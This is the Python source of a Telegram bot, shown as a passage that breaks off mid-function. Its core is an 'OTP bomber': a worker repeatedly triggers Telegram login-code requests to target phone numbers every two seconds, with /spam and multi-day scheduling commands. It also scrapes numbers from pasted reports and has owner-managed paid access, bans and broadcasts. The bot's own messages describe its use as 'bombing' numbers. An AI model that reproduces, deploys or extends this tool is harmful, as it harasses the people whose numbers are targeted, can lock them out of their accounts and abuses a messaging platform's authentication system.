# language: Python, file: main.py, runtime: Python 3.10+
#
# Custom keyboard markup: persistent ReplyKeyboard bottom bar + colored pill
# InlineKeyboardMarkup menus (colored dot accents + rounded 2-col/full-width layout).

import asyncio
import json
import logging
import os
import re
import time
import traceback
from collections import defaultdict
from pathlib import Path

import httpx
from dotenv import load_dotenv
from telegram import (
    Update,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    KeyboardButton,
    ReplyKeyboardMarkup,
)
from telegram.constants import ChatMemberStatus
from telegram.error import BadRequest, Conflict, Forbidden, NetworkError
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)
from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import (
    FloodWaitError,
    PhoneNumberInvalidError,
    PhoneNumberBannedError,
    PhonePasswordFloodError,
)

load_dotenv()

# ─── CONFIG ───────────────────────────────────────────────────────────────────
BOT_TOKEN = os.getenv("BOT_TOKEN")
API_ID = int(os.getenv("API_ID", "0"))
API_HASH = os.getenv("API_HASH")
OWNER_USERNAME = os.getenv("OWNER_USERNAME", "jameendar")

OWNER_IDS = {
    int(x.strip())
    for x in os.getenv("OWNER_IDS", "").split(",")
    if x.strip().isdigit()
}

if not BOT_TOKEN or not API_ID or not API_HASH:
    raise SystemExit("Missing BOT_TOKEN / API_ID / API_HASH in env")
if not OWNER_IDS:
    raise SystemExit("Missing OWNER_IDS in env")

MIN_LIMIT_HOURS = 7
SEND_INTERVAL = 2
DATA_FILE = Path("bot_data.json")

PHONE_FIND_RE = re.compile(r"\+\d{8,15}")
PHONE_STRICT_RE = re.compile(r"^\+\d{8,15}$")

# ─── STATE ────────────────────────────────────────────────────────────────────
active_jobs: dict[int, dict[str, asyncio.Task]] = defaultdict(dict)
schedules: dict[int, dict[str, dict]] = defaultdict(dict)
pending_input: dict[int, str] = {}
_alert_last: dict[str, float] = {}
ALERT_COOLDOWN = 120.0

logging.basicConfig(
    format="%(asctime)s - %(levelname)s - %(name)s - %(message)s",
    level=logging.INFO,
)
log = logging.getLogger("otp_bot")
logging.getLogger("httpx").setLevel(logging.WARNING)
logging.getLogger("telethon").setLevel(logging.WARNING)


# ─── PERSISTENCE ──────────────────────────────────────────────────────────────
def _default_data() -> dict:
    return {
        "access": {},
        "bans": [],
        "open_mode": False,
        "known_users": [],
        "force_join_enabled": False,
        "force_channel": "",
        "force_group": "",
    }


def load_data() -> dict:
    if DATA_FILE.exists():
        try:
            with open(DATA_FILE, "r", encoding="utf-8") as f:
                raw = json.load(f)
            base = _default_data()
            base.update(raw)
            return base
        except Exception as e:
            log.error("load bot_data.json failed: %s", e)
    return _default_data()


def save_data(data: dict) -> None:
    try:
        with open(DATA_FILE, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2)
    except Exception as e:
        log.error("save bot_data.json failed: %s", e)


def _mutate(fn):
    data = load_data()
    fn(data)
    save_data(data)
    _refresh_caches()


# ─── CACHE LAYER ──────────────────────────────────────────────────────────────
_known_cache: set[int] = set()
_bans_cache: set[int] = set()
_access_cache: dict[str, float] = {}
_open_cache: bool = False
_fj_cache: tuple[bool, str, str] = (False, "", "")


def _refresh_caches() -> None:
    global _known_cache, _bans_cache, _access_cache, _open_cache, _fj_cache
    d = load_data()
    _known_cache = {int(x) for x in d.get("known_users", []) if str(x).isdigit()}
    _bans_cache = {int(x) for x in d.get("bans", []) if str(x).lstrip("-").isdigit()}
    _access_cache = {str(k): (v if v == -1 else float(v)) for k, v in d.get("access", {}).items()}
    _open_cache = bool(d.get("open_mode", False))
    _fj_cache = (
        bool(d.get("force_join_enabled", False)),
        (d.get("force_channel") or "").strip(),
        (d.get("force_group") or "").strip(),
    )


_refresh_caches()


# ─── ACCESS / BAN ─────────────────────────────────────────────────────────────
def is_owner(uid: int) -> bool:
    return uid in OWNER_IDS


def is_banned(uid: int) -> bool:
    return uid in _bans_cache


def is_open_mode() -> bool:
    return _open_cache


def has_access(uid: int) -> bool:
    if is_owner(uid):
        return True
    if is_banned(uid):
        return False
    if is_open_mode():
        return True
    val = _access_cache.get(str(uid))
    if val is None:
        return False
    if val == -1:
        return True
    if time.time() < float(val):
        return True
    _mutate(lambda d: d.get("access", {}).pop(str(uid), None))
    return False


def access_days_left(uid: int) -> float:
    val = _access_cache.get(str(uid))
    if val is None:
        return 0.0
    if val == -1:
        return -1.0
    return max(0.0, (float(val) - time.time()) / 86400)


def add_known_user(uid: int) -> None:
    if uid in _known_cache:
        return
    def _m(d):
        users = set(int(x) for x in d.get("known_users", []) if str(x).isdigit())
        if uid not in users:
            users.add(uid)
            d["known_users"] = list(users)
    _mutate(_m)


# ─── ALERTS ───────────────────────────────────────────────────────────────────
async def alert_owners(bot, text: str, key: str | None = None) -> None:
    now = time.time()
    if key:
        if now - _alert_last.get(key, 0.0) < ALERT_COOLDOWN:
            return
        _alert_last[key] = now
    for oid in OWNER_IDS:
        try:
            await bot.send_message(oid, text[:4000])
        except Exception as e:
            log.warning("alert owner %s failed: %s", oid, e)


def log_exception(ctx: str, exc: BaseException) -> None:
    log.error("%s: %s\n%s", ctx, exc, traceback.format_exc())


# ─── FORCE JOIN ───────────────────────────────────────────────────────────────
def force_join_config() -> tuple[bool, str, str]:
    return _fj_cache


def _normalize_chat(v: str) -> str:
    v = v.strip()
    if "t.me/" in v:
        part = v.split("t.me/")[-1].split("?")[0]
        if part.startswith("+"):
            return v
        return "@" + part.lstrip("@")
    if v.startswith("@"):
        return v
    if v.lstrip("-").isdigit():
        return v
    return "@" + v


def _join_link(v: str) -> str | None:
    v = v.strip()
    if not v:
        return None
    if v.startswith("http"):
        return v
    if "t.me/" in v:
        return "https://" + v.lstrip("/")
    if v.startswith("@"):
        return f"https://t.me/{v[1:]}"
    return None


async def _is_member(bot, chat: str, uid: int) -> bool | None:
    """
    True  = confirmed member
    False = confirmed NOT a member
    None  = cannot check → fail-open
    """
    if not chat:
        return True
    if "t.me/+" in chat or chat.startswith("+"):
        return True
    try:
        member = await bot.get_chat_member(_normalize_chat(chat), uid)
        return member.status in (
            ChatMemberStatus.MEMBER,
            ChatMemberStatus.ADMINISTRATOR,
            ChatMemberStatus.OWNER,
            ChatMemberStatus.RESTRICTED,
        )
    except (BadRequest, Forbidden) as e:
        log.warning("membership check %s / %s: %s — failing open", chat, uid, e)
        return None
    except Exception as e:
        log.warning("membership unexpected: %s — failing open", e)
        return None


async def check_force_join(bot, uid: int) -> tuple[bool, str, InlineKeyboardMarkup | None]:
    enabled, ch, grp = force_join_config()
    if not enabled or (not ch and not grp):
        return True, "", None
    if not is_open_mode():
        return True, "", None

    missing = []
    rows = []

    if ch:
        m = await _is_member(bot, ch, uid)
        if m is False:
            missing.append("channel")
            link = _join_link(ch)
            if link:
                rows.append([InlineKeyboardButton("🟢 📢 Join Channel", url=link)])

    if grp:
        m = await _is_member(bot, grp, uid)
        if m is False:
            missing.append("group")
            link = _join_link(grp)
            if link:
                rows.append([InlineKeyboardButton("🟢 👥 Join Group", url=link)])

    if not missing:
        return True, "", None

    rows.append([InlineKeyboardButton("🔵 🔄 I've Joined — Recheck", callback_data="fj:recheck")])
    text = "⚠️ You must join the required " + " + ".join(missing) + " first."
    return False, text, InlineKeyboardMarkup(rows)


# ─── PHONE HELPERS ────────────────────────────────────────────────────────────
def extract_phones(text: str) -> list[str]:
    if not text:
        return []
    cleaned = text.replace("\u00a0", " ").replace("\u200b", "").replace("\ufeff", "")
    seen, out = set(), []
    for n in PHONE_FIND_RE.findall(cleaned):
        if n not in seen:
            seen.add(n)
            out.append(n)
    return out


def message_text(msg) -> str:
    if not msg:
        return ""
    parts = []
    if msg.text:
        parts.append(msg.text)
    if msg.caption:
        parts.append(msg.caption)
    return "\n".join(parts)


def is_valid_phone(text: str) -> bool:
    return bool(PHONE_STRICT_RE.match(text.strip()))


# ─── WORKER ───────────────────────────────────────────────────────────────────
async def otp_worker(
    user_id: int,
    phone: str,
    chat_id: int,
    bot,
    until_ts: float | None = None,
    epoch: int = 0,
):
    log.info("Worker START user=%s phone=%s until=%s epoch=%s",
             user_id, phone, until_ts, epoch)
    client = TelegramClient(StringSession(), API_ID, API_HASH)
    try:
        while True:
            if until_ts is not None and time.time() >= until_ts:
                try:
                    await bot.send_message(chat_id, f"⏰ Schedule ended for {phone}.\nOTP sending stopped.")
                except Exception:
                    pass
                break

            try:
                if not client.is_connected():
                    await client.connect()
                await client.send_code_request(phone)
                log.info("OTP sent → %s (user %s)", phone, user_id)

            except FloodWaitError as e:
                wait = int(getattr(e, "seconds", 0) or 0)
                if wait / 3600.0 >= MIN_LIMIT_HOURS:
                    try:
                        await bot.send_message(
                            chat_id,
                            f"🚫 OTP Sending Stopped!\n"
                            f"Number: {phone}\n"
                            f"Error: Telegram Rate Limit (FloodWait)\n"
                            f"Wait required: ~{wait/3600:.1f} hours ({wait}s)\n"
                            f"Stopping the process."
                        )
                    except Exception:
                        pass
                    break
                await asyncio.sleep(wait)
                continue

            except PhonePasswordFloodError as e:
                wait = int(getattr(e, "seconds", 0) or 0)
                if wait <= 0:
                    m = re.search(r"(\d+)\s*(second|minute|hour|day)", str(e), re.I)
                    if m:
                        n = int(m.group(1))
                        wait = n * {"second": 1, "minute": 60, "hour": 3600, "day": 86400}[m.group(2).lower()]
                if wait <= 0:
                    try:
                        await bot.send_message(
                            chat_id,
                            f"🚫 OTP Sending Stopped!\nNumber: {phone}\n"
                            f"Error: PhonePasswordFloodError (no timer returned).\n"
                            f"Stopping the process."
                        )
                    except Exception:
                        pass
                    break
                if wait / 3600.0 >= MIN_LIMIT_HOURS:
                    try:
                        await bot.send_message(
                            chat_id,
                            f"🚫 OTP Sending Stopped!\nNumber: {phone}\n"
                            f"Error: PhonePasswordFloodError\n"
                            f"Wait required: ~{wait/3600:.1f} hours ({wait}s)\n"
                            f"Stopping the process."
                        )
                    except Exception:
                        pass
                    break
                await asyncio.sleep(wait)
                continue

            except (PhoneNumberInvalidError, PhoneNumberBannedError) as e:
                try:
                    await bot.send_message(chat_id, f"❌ {phone} rejected by Telegram: {e}")
                except Exception:
                    pass
                break

            except asyncio.CancelledError:
                raise

            except Exception as ex:
                log_exception(f"transient worker err {phone}", ex)
                await alert_owners(
                    bot,
                    f"⚠️ Worker error\nUser: {user_id}\nPhone: {phone}\n"
                    f"{type(ex).__name__}: {ex}",
                    key=f"worker:{phone}",
                )
                await asyncio.sleep(5)
                continue

            await asyncio.sleep(SEND_INTERVAL)

    except asyncio.CancelledError:
        log.info("Worker CANCELLED user=%s phone=%s", user_id, phone)
        raise
    except Exception as ex:
        log_exception(f"worker crash {phone}", ex)
        try:
            await bot.send_message(chat_id, f"❌ Worker crashed for {phone}: {ex}")
        except Exception:
            pass
        await alert_owners(
            bot,
            f"🔥 Worker crash\nUser: {user_id}\nPhone: {phone}\n"
            f"{type(ex).__name__}: {ex}",
            key=f"crash:{phone}",
        )
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass
        jobs = active_jobs.get(user_id)
        if jobs is not None:
            current = jobs.get(phone)
            if current is asyncio.current_task():
                jobs.pop(phone, None)
            if not jobs:
                active_jobs.pop(user_id, None)
        scheds = schedules.get(user_id)
        if scheds is not None:
            s = scheds.get(phone)
            if s and s.get("epoch", 0) == epoch:
                scheds.pop(phone, None)
            if not scheds:
                schedules.pop(user_id, None)
        log.info("Worker END user=%s phone=%s", user_id, phone)


# ─── JOB CONTROL ──────────────────────────────────────────────────────────────
async def start_job(user_id: int, phone: str, chat_id: int, bot,
                    until_ts: float | None = None) -> str:
    phone = phone.strip()
    if not is_valid_phone(phone):
        return "❌ Invalid phone number format. Include country code (e.g. +919876543210)."
    if phone in active_jobs.get(user_id, {}):
        return f"⚠️ You are already bombing {phone}! Use /stop {phone} to stop it."

    epoch = int(time.time() * 1000) % 1_000_000_000
    task = asyncio.create_task(
        otp_worker(user_id, phone, chat_id, bot, until_ts=until_ts, epoch=epoch)
    )
    active_jobs[user_id][phone] = task

    if until_ts:
        schedules[user_id][phone] = {
            "until": until_ts, "chat_id": chat_id, "task": task, "epoch": epoch,
        }
        days = max(0.0, (until_ts - time.time()) / 86400)
        return (
            f"🚀 Started sending OTPs to {phone}!\n"
            f"📅 Scheduled for ~{days:.1f} day(s).\n"
            f"Stops when ≥{MIN_LIMIT_HOURS}h limit hit, schedule ends, or /stop."
        )

    return (
        f"🚀 Started sending OTPs to {phone}!\n"
        f"Stops when ≥{MIN_LIMIT_HOURS}h limit hit or /stop."
    )


async def start_jobs_multi(user_id: int, phones: list[str], chat_id: int, bot,
                           until_ts: float | None = None) -> str:
    if not phones:
        return "❌ No valid phone numbers found."
    lines = []
    for p in phones:
        lines.append(await start_job(user_id, p, chat_id, bot, until_ts=until_ts))
        await asyncio.sleep(0.12)
    if len(phones) == 1:
        return lines[0]
    return f"📦 Processed {len(phones)} number(s):\n\n" + "\n\n".join(lines)


async def stop_jobs(user_id: int, phone: str | None = None) -> str:
    jobs = active_jobs.get(user_id)
    if not jobs:
        return (
            "ℹ️ No active OTP processes.\n\n"
            "(Tip: You can stop a specific number by typing /stop +123456789)"
        )

    if phone:
        phone = phone.strip()
        task = jobs.pop(phone, None)
        if task is None:
            return (
                f"ℹ️ No active process found for {phone}.\n\n"
                f"(Tip: You can stop a specific number by typing /stop +123456789)"
            )
        task.cancel()
        try:
            await task
        except (asyncio.CancelledError, Exception):
            pass
        if not active_jobs.get(user_id):
            active_jobs.pop(user_id, None)
        s = schedules.get(user_id)
        if s:
            s.pop(phone, None)
            if not s:
                schedules.pop(user_id, None)
        return (
            f"🛑 Stopped 1 active OTP process.\n\n"
            f"(Tip: You can stop a specific number by typing /stop +123456789)"
        )

    numbers = list(jobs.keys())
    count = len(numbers)
    for t in list(jobs.values()):
        t.cancel()
    for t in list(jobs.values()):
        try:
            await t
        except (asyncio.CancelledError, Exception):
            pass
    active_jobs.pop(user_id, None)
    schedules.pop(user_id, None)

    return (
        f"🛑 Stopped {count} active OTP process{'es' if count != 1 else ''}.\n\n"
        f"(Tip: You can stop a specific number by typing /stop +123456789)"
    )


# ─── GATE ─────────────────────────────────────────────────────────────────────
async def gate(update: Update, context: ContextTypes.DEFAULT_TYPE) -> bool:
    uid = update.effective_user.id
    add_known_user(uid)

    if is_banned(uid):
        await update.effective_message.reply_text(
            f"🚫 You are banned.\nContact @{OWNER_USERNAME} to appeal."
        )
        return False

    if is_owner(uid):
        return True

    if is_open_mode():
        ok, msg, markup = await check_force_join(context.bot, uid)
        if not ok:
            await update.effective_message.reply_text(msg, reply_markup=markup)
            return False
        return True

    if not has_access(uid):
        await update.effective_message.reply_text(
            f"🔒 Access denied.\nContact @{OWNER_USERNAME} to get access."
        )
        return False
    return True


# ─── SAFE EDIT / ANSWER ───────────────────────────────────────────────────────
async def _safe_edit(q, text: str, **kw) -> None:
    try:
        await q.edit_message_text(text, **kw)
    except BadRequest as e:
        low = str(e).lower()
        if "not modified" in low or "message to edit not found" in low:
            return
        raise


async def _safe_answer(q, *args, **kw) -> None:
    try:
        await q.answer(*args, **kw)
    except BadRequest as e:
        low = str(e).lower()
        if "too old" in low or "query is too old" in low:
            return
        raise


# ─── CUSTOM KEYBOARDS ─────────────────────────────────────────────────────────
BTN_MENU = "🟢 📱 Menu"
BTN_STATUS = "🔵 📊 Status"
BTN_ADMIN = "🟣 🛠 Admin"
BTN_HELP = "🟡 ❓ Help"
BTN_STOP = "🔴 🛑 Stop All"

REPLY_ACTIONS = {
    BTN_MENU: "menu",
    BTN_STATUS: "status",
    BTN_ADMIN: "admin",
    BTN_HELP: "help",
    BTN_STOP: "stop",
}


def kb_reply_main(uid: int) -> ReplyKeyboardMarkup:
    """Persistent custom bottom keyboard, pill-style rows."""
    rows = [
        [KeyboardButton(BTN_MENU), KeyboardButton(BTN_STATUS)],
    ]
    if is_owner(uid):
        rows.append([KeyboardButton(BTN_ADMIN), KeyboardButton(BTN_HELP)])
    else:
        rows.append([KeyboardButton(BTN_HELP)])
    rows.append([KeyboardButton(BTN_STOP)])
    return ReplyKeyboardMarkup(
        rows,
        resize_keyboard=True,
        is_persistent=True,
        one_time_keyboard=False,
        input_field_placeholder="Send number or tap a button…",
    )


def kb_main(uid: int) -> InlineKeyboardMarkup:
    rows = [
        [
            InlineKeyboardButton("🔵 📱 How to Use", callback_data="menu:help"),
            InlineKeyboardButton("🟠 📊 My Status", callback_data="menu:status"),
        ],
    ]
    if is_owner(uid):
        rows.append([InlineKeyboardButton("🟣 🛠 Admin Panel", callback_data="admin:panel")])
    rows.append([InlineKeyboardButton("⚪ ✖️ Close", callback_data="menu:close")])
    return InlineKeyboardMarkup(rows)


def kb_admin_panel() -> InlineKeyboardMarkup:
    open_label = "🔴 🔒 Lock Bot" if is_open_mode() else "🟢 🔓 Open Bot"
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("🟣 👥 Users", callback_data="admin:users"),
            InlineKeyboardButton("🔴 🚫 Bans", callback_data="admin:bans"),
        ],
        [
            InlineKeyboardButton(open_label, callback_data="admin:open_toggle"),
            InlineKeyboardButton("🟡 📢 Force Join", callback_data="admin:force"),
        ],
        [
            InlineKeyboardButton("🟠 📊 Stats", callback_data="admin:stats"),
            InlineKeyboardButton("🟠 📣 Broadcast", callback_data="admin:broadcast"),
        ],
        [InlineKeyboardButton("⚪ ◀️ Back", callback_data="menu:main")],
    ])


def kb_users() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("🟢 ➕ Add User", callback_data="admin:adduser"),
            InlineKeyboardButton("🔴 ➖ Remove User", callback_data="admin:removeuser"),
        ],
        [
            InlineKeyboardButton("🔵 📋 List Accessed", callback_data="admin:list_access"),
            InlineKeyboardButton("🔵 🔄 Refresh", callback_data="admin:list_access"),
        ],
        [InlineKeyboardButton("⚪ ◀️ Back", callback_data="admin:panel")],
    ])


def kb_bans() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("🔴 🚫 Ban User", callback_data="admin:ban"),
            InlineKeyboardButton("🟢 ✅ Unban User", callback_data="admin:unban"),
        ],
        [InlineKeyboardButton("🔵 📋 List Banned", callback_data="admin:list_bans")],
        [InlineKeyboardButton("⚪ ◀️ Back", callback_data="admin:panel")],
    ])


def kb_force() -> InlineKeyboardMarkup:
    enabled, ch, grp = force_join_config()
    toggle_label = "🔴 Turn OFF Force Join" if enabled else "🟢 Turn ON Force Join"
    return InlineKeyboardMarkup([
        [InlineKeyboardButton(toggle_label, callback_data="admin:force_toggle")],
        [
            InlineKeyboardButton("🔵 📢 Set Channel", callback_data="admin:setchannel"),
            InlineKeyboardButton("🔵 👥 Set Group", callback_data="admin:setgroup"),
        ],
        [InlineKeyboardButton("🔴 🧹 Clear Both", callback_data="admin:force_clear")],
        [InlineKeyboardButton("⚪ ◀️ Back", callback_data="admin:panel")],
    ])


def kb_cancel(cb: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔴 ✖️ Cancel", callback_data=cb)]
    ])


# ─── HELP / STATUS TEXT ───────────────────────────────────────────────────────
HELP_TEXT = (
    "👋 Welcome to the OTP Bot.\n\n"
    "Sends OTPs to phone number(s) every 2 seconds until a long rate-limit hits.\n\n"
    "📌 Private chat:\n"
    "  • one number:  +919876543210\n"
    "  • many numbers (new line or space):\n"
    "      +12025550192\n"
    "      +919876543210\n"
    "  • Mail Binding Audit Report (paste/forward) — all +numbers pulled automatically\n\n"
    "📌 Group chat: /spam +919876543210\n"
    "               /spam +12025550192 +919876543210\n\n"
    "/stop — stop ALL your jobs\n"
    "/stop +919876543210 — stop one number\n\n"
    "📅 Schedule (run until N days):\n"
    "  • reply / tag a numbers message with /schedule 3\n"
    "  • or: /schedule 3 +12025550192 +919876543210\n"
    "  • /off  (reply to same message) — stop those numbers\n"
    "  • /unschedule — stop ALL your scheduled / active jobs\n\n"
    "🛠 Admin: /admin — panel with buttons"
)


def _status_tag(uid: int) -> str:
    left = access_days_left(uid)
    if is_owner(uid):
        return "👑 Owner"
    if is_banned(uid):
        return "🚫 Banned"
    if left == -1:
        return "♾ Forever access"
    if left > 0:
        return f"✅ Access: {left:.1f} day(s) left"
    if is_open_mode():
        return "🌐 Open mode (force-join may apply)"
    return "🔒 No access"


def _admin_panel_text() -> str:
    enabled, ch, grp = force_join_config()
    return (
        f"🛠 Admin Panel\n\n"
        f"🌐 Open mode: {'🟢 ON' if is_open_mode() else '🔴 OFF'}\n"
        f"📢 Force join: {'🟢 ON' if enabled else '🔴 OFF'}\n"
        f"  • Channel: {ch or '(none)'}\n"
        f"  • Group: {grp or '(none)'}"
    )


# ─── REPLY KEYBOARD NAV ───────────────────────────────────────────────────────
async def _handle_reply_nav(update: Update, context: ContextTypes.DEFAULT_TYPE, action: str):
    uid = update.effective_user.id

    if action in ("menu", "help"):
        if not await gate(update, context):
            return
        await update.message.reply_text(HELP_TEXT, reply_markup=kb_main(uid))
        return

    if action == "status":
        if not await gate(update, context):
            return
        await update.message.reply_text(
            f"📊 My Status\n\nUser ID: {uid}\n{_status_tag(uid)}",
            reply_markup=kb_main(uid),
        )
        return

    if action == "admin":
        if not is_owner(uid):
            await update.message.reply_text("🚫 Admin only.")
            return
        await update.message.reply_text(_admin_panel_text(), reply_markup=kb_admin_panel())
        return

    if action == "stop":
        if not await gate(update, context):
            return
        reply = await stop_jobs(uid, None)
        await update.message.reply_text(reply)
        return


# ─── USER HANDLERS ────────────────────────────────────────────────────────────
async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    add_known_user(uid)
    if not await gate(update, context):
        return
    await update.message.reply_text(HELP_TEXT, reply_markup=kb_reply_main(uid))
    await update.message.reply_text("📋 Quick Actions", reply_markup=kb_main(uid))


async def cmd_spam(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await gate(update, context):
        return
    raw = " ".join(context.args) if context.args else ""
    phones = extract_phones(raw)
    if not phones:
        await update.message.reply_text(
            "Usage:\n/spam +919876543210\n/spam +12025550192 +919876543210"
        )
        return
    reply = await start_jobs_multi(
        update.effective_user.id, phones, update.effective_chat.id, context.bot
    )
    await update.message.reply_text(reply)


async def cmd_stop(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await gate(update, context):
        return
    phone = None
    if context.args:
        phones = extract_phones(" ".join(context.args))
        phone = phones[0] if phones else context.args[0]
    reply = await stop_jobs(update.effective_user.id, phone)
    await update.message.reply_text(reply)


async def cmd_schedule(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await gate(update, context):
        return
    args = context.args or []
    if not args:
        await update.message.reply_text(
            "Usage:\n"
            "1) Reply to a numbers message with: /schedule <days>\n"
            "2) Or one line: /schedule 3 +12025550192 +919876543210"
        )
        return
    try:
        days = float(args[0])
        if days <= 0:
            raise ValueError
    except ValueError:
        await update.message.reply_text("First argument must be a positive number of days.")
        return

    phones = extract_phones(" ".join(args[1:]))
    if update.message.reply_to_message:
        phones.extend(extract_phones(message_text(update.message.reply_to_message)))

    seen, uniq = set(), []
    for p in phones:
        if p not in seen:
            seen.add(p)
            uniq.append(p)
    phones = uniq

    if not phones:
        await update.message.reply_text(
            "No phone numbers found. Reply / tag a numbers message, or include them inline."
        )
        return

    until_ts = time.time() + days * 86400
    for p in phones:
        if p in active_jobs.get(update.effective_user.id, {}):
            await stop_jobs(update.effective_user.id, p)

    reply = await start_jobs_multi(
        update.effective_user.id, phones, update.effective_chat.id, context.bot,
        until_ts=until_ts,
    )
    await update.message.reply_text(reply)


async def cmd_off(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await gate(update, context):
        return
    phones = []
    if update.message.reply_to_message:
        phones = extract_phones(message_text(update.message.reply_to_message))
    if context.args:
        phones.extend(extract_phones(" ".join(context.args)))
    seen, uniq = set(), []
    for p in phones:
        if p not in seen:
            seen.add(p)
            uniq.append(p)
    phones = uniq

    if not phones:
        await update.message.reply_text(
            "Reply to a numbers message with /off, or: /off +12025550192 ..."
        )
        return

    lines = [await stop_jobs(update.effective_user.id, p) for p in phones]
    await update.message.reply_text("\n".join(lines))


async def cmd_unschedule(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await gate(update, context):
        return
    reply = await stop_jobs(update.effective_user.id, phone=None)
    await update.message.reply_text(reply)


# ─── ADMIN COMMANDS ───────────────────────────────────────────────────────────
async def cmd_admin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return
    await update.message.reply_text(_admin_panel_text(), reply_markup=kb_admin_panel())


async def cmd_adduser(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return
    if len(context.args) < 2:
        await update.message.reply_text("Usage: /adduser <user_id> <days|forever>")
        return
    try:
        uid = int(context.args[0])
    except ValueError:
        await update.message.reply_text("user_id must be a number.")
        return
    token = context.args[1].lower()
    if token == "forever":
        _mutate(lambda d: d["access"].__setitem__(str(uid), -1))
        await update.message.reply_text(f"✅ User {uid} granted FOREVER access.")
    else:
        try:
            days = float(token)
        except ValueError:
            await update.message.reply_text("days must be a number or 'forever'.")
            return
        _mutate(lambda d: d["access"].__setitem__(str(uid), time.time() + days * 86400))
        await update.message.reply_text(f"✅ User {uid} granted {days} day(s).")


async def cmd_removeuser(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text("Usage: /removeuser <user_id>")
        return
    try:
        uid = int(context.args[0])
    except ValueError:
        await update.message.reply_text("user_id must be a number.")
        return
    _mutate(lambda d: d["access"].pop(str(uid), None))
    await update.message.reply_text(f"✅ User {uid} removed (if present).")


async def cmd_ban(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id) or not context.args:
        return
    try:
        uid = int(context.args[0])
    except ValueError:
        return
    def _m(d):
        bans = set(int(x) for x in d.get("bans", []))
        bans.add(uid)
        d["bans"] = list(bans)
    _mutate(_m)
    await stop_jobs(uid, phone=None)
    await update.message.reply_text(f"🚫 User {uid} banned.")


async def cmd_unban(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id) or not context.args:
        return
    try:
        uid = int(context.args[0])
    except ValueError:
        return
    def _m(d):
        d["bans"] = [int(x) for x in d.get("bans", []) if int(x) != uid]
    _mutate(_m)
    await update.message.reply_text(f"✅ User {uid} unbanned (if was banned).")


async def cmd_open(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return
    _mutate(lambda d: d.__setitem__("open_mode", True))
    await update.message.reply_text(
        "✅ Bot is OPEN.\nForce join required only if channel/group configured."
    )


async def cmd_lock(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return
    _mutate(lambda d: d.__setitem__("open_mode", False))
    await update.message.reply_text("🔒 Bot is LOCKED. Only accessed users + owners can use it.")


async def cmd_broadcast(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return
    text = " ".join(context.args).strip() if context.args else ""
    if not text and update.message.reply_to_message:
        text = message_text(update.message.reply_to_message).strip()
    if not text:
        await update.message.reply_text(
            "Usage:\n/broadcast <message>\nor reply to a message with /broadcast"
        )
        return

    users = set(_known_cache)
    for k in _access_cache:
        if str(k).lstrip("-").isdigit():
            users.add(int(k))
    users.update(OWNER_IDS)

    sent = failed = 0
    for u in users:
        try:
            await context.bot.send_message(u, text)
            sent += 1
            await asyncio.sleep(0.05)
        except Exception:
            failed += 1
    await update.message.reply_text(f"📣 Broadcast done. Sent: {sent} | Failed: {failed}")


# ─── CALLBACK HANDLER ─────────────────────────────────────────────────────────
async def cb_router(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    if not q:
        return
    data = q.data or ""
    uid = q.from_user.id

    is_admin_cb = data.startswith("admin:")

    if is_admin_cb and not is_owner(uid):
        await _safe_answer(q, "Admin only.", show_alert=True)
        return

    await _safe_answer(q)
    pending_input.pop(uid, None)

    # ─── USER MENU ───
    if data == "menu:main" or data == "menu:help":
        await _safe_edit(q, HELP_TEXT, reply_markup=kb_main(uid))
        return

    if data == "menu:close":
        try:
            await q.message.delete()
        except Exception:
            await _safe_edit(q, "✖️ Closed.", reply_markup=kb_main(uid))
        return

    if data == "menu:status":
        await _safe_edit(
            q,
            f"📊 My Status\n\nUser ID: <code>{uid}</code>\n{_status_tag(uid)}",
            parse_mode="HTML",
            reply_markup=kb_main(uid),
        )
        return

    if data == "fj:recheck":
        ok, msg, markup = await check_force_join(context.bot, uid)
        if ok:
            await _safe_edit(
                q,
                "✅ Verified! You can use the bot now.\n\nSend a phone number or open the menu.",
                reply_markup=kb_main(uid),
            )
        else:
            await _safe_edit(q, msg, reply_markup=markup)
        return

    # ─── ADMIN PANEL ───
    if data == "admin:panel":
        await _safe_edit(q, _admin_panel_text(), reply_markup=kb_admin_panel())
        return

    if data == "admin:users":
        await _safe_edit(q, "👥 Users", reply_markup=kb_users())
        return

    if data == "admin:bans":
        await _safe_edit(q, "🚫 Bans", reply_markup=kb_bans())
        return

    if data == "admin:open_toggle":
        _mutate(lambda d: d.__setitem__("open_mode", not bool(d.get("open_mode", False))))
        await _safe_edit(q, _admin_panel_text(), reply_markup=kb_admin_panel())
        return

    if data == "admin:force":
        await _safe_edit(q, "📢 Force Join Settings", reply_markup=kb_force())
        return

    if data == "admin:force_toggle":
        _mutate(lambda d: d.__setitem__(
            "force_join_enabled", not bool(d.get("force_join_enabled", False))
        ))
        await _safe_edit(q, "📢 Force Join Settings", reply_markup=kb_force())
        return

    if data == "admin:force_clear":
        def _m(d):
            d["force_channel"] = ""
            d["force_group"] = ""
